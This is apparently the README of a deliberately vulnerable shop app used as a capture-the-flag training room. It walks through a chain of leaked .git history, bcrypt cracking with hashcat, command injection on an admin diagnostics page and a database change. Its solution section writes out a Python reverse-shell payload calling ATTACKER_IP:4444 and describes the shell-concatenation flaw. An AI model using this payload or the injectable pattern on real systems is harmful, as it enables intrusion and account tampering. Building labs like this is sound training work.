# Sally's Shop Advanced

A deliberately vulnerable training room built as a **chain** of steps, not a single
bug. The goal is to upgrade your own account from Free to **Premium** and read the
token the premium area shows.

This image is a lab target, not production code. Every weakness is intentional.

## The story

You are the member `evilTwin` (password `kali1234`). The shop works like a real
one: browse the shelf, add candles and soaps to the cart and check out with the
$40 of store credit on your account. Premium is a flag on your account in the
database, and only the shop's server can change it. You reach the server through
the staff tooling, which is admin-only.

The admin account is premium too (the leaked seed says so), but the monthly drop
token goes to member accounts only, so signing in as admin is not enough on its
own: the shell and database steps are still needed.

## The chain

1. **Recon - exposed `.git`.** The web root serves its `.git` directory. Dump it
   (`git-dumper`) and read the history: a committed `db/seed.sql` (later "removed")
   contains the `admin` bcrypt hash.
2. **Crack the hash.** The admin password is a weak word. Crack the bcrypt hash
   offline with `hashcat -m 3200` or `john` and `rockyou.txt`, then sign in as
   `admin`.
3. **Command injection -> reverse shell.** The admin-only page
   `/admin/diagnostics` pastes the host you type straight into a shell command.
   Inject a reverse shell and catch it with `nc -lvnp 4444`.
4. **Database -> Premium.** With a shell, read `config.py` to find the database
   (`/tmp/shop.db`), then flip your account and read the flag from `/premium`.

## The vulnerabilities, in the code

- `app.py`, `git_leak()` - serves `/.git/...` as static files (source disclosure).
- `app.py`, `diagnostics()` - `subprocess.run("nslookup " + target, shell=True)`
  concatenates user input into a shell command (command injection).
- The login (`login()`) is **not** injectable: it uses a parameterised query and
  bcrypt. Breaking in is meant to happen through recon, not SQLi.
- Everything else is closed on purpose so the chain cannot be skipped: templates
  (`templates.py`) are autoescaped, redirects only follow local paths, and the
  session secret is random per container unless `SECRET_KEY` is set.

## Intended solution

```bash
# 1. dump the exposed git repo and read the leaked hash
git-dumper http://TARGET:8350/.git dump
cd dump && git log --oneline && git show <commit>:db/seed.sql

# 2. crack the bcrypt hash (rockyou)
hashcat -m 3200 hash.txt rockyou.txt      # -> admin : sunshine

# 3. sign in as admin, then on /admin/diagnostics submit a host of:
#    example.com; python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])' &
#    (the trailing & detaches the shell so the request returns)

# 4. in the caught shell, flip your account to premium, then reload /premium
python3 -c "import sqlite3;c=sqlite3.connect('/tmp/shop.db');c.execute(\"UPDATE users SET is_premium=1 WHERE username='evilTwin'\");c.commit()"
```

## Flag

The flag comes from the `PWNLABS_FLAG` environment variable, injected by the
platform (one value per lab). The app reads it into memory and removes it from the
environment, so a shell cannot read it with `env`; it is shown only on `/premium`,
and only once your account is premium.

> v1 has a single flag (the premium one). When the platform supports several flags
> per room, the admin-panel step and the shell step get their own flags too.

## Runtime notes

The platform runs every room with a read-only root filesystem, all Linux
capabilities dropped, no new privileges, memory and PID limits, and an isolated
network. To fit:

- the SQLite database is created at startup in `/tmp` (the only writable path);
- the app runs as a non-root user and listens on port `8350`;
- the diagnostic uses `nslookup` (not `ping`, which needs `NET_RAW`, a dropped
  capability);
- the reverse shell uses `python3` (present in the image; alpine has no `bash` and
  a stripped `nc`). It needs the container to be able to reach your listener - fine
  for a local demo, but a hosted deployment needs the attacker on the lab network.

## Build

```powershell
docker build -t pwnlabs/sally-shop-advanced:latest rooms/sally-shop-advanced
```

The orchestrator does not pull images, so the image must be built on the Docker
host before a lab can start.

## Run it on its own (without the platform)

```powershell
docker run --rm -e PWNLABS_FLAG="pwnlabs{demo}" -p 8350:8350 pwnlabs/sally-shop-advanced:latest
```

Then open http://localhost:8350 and work the chain above.
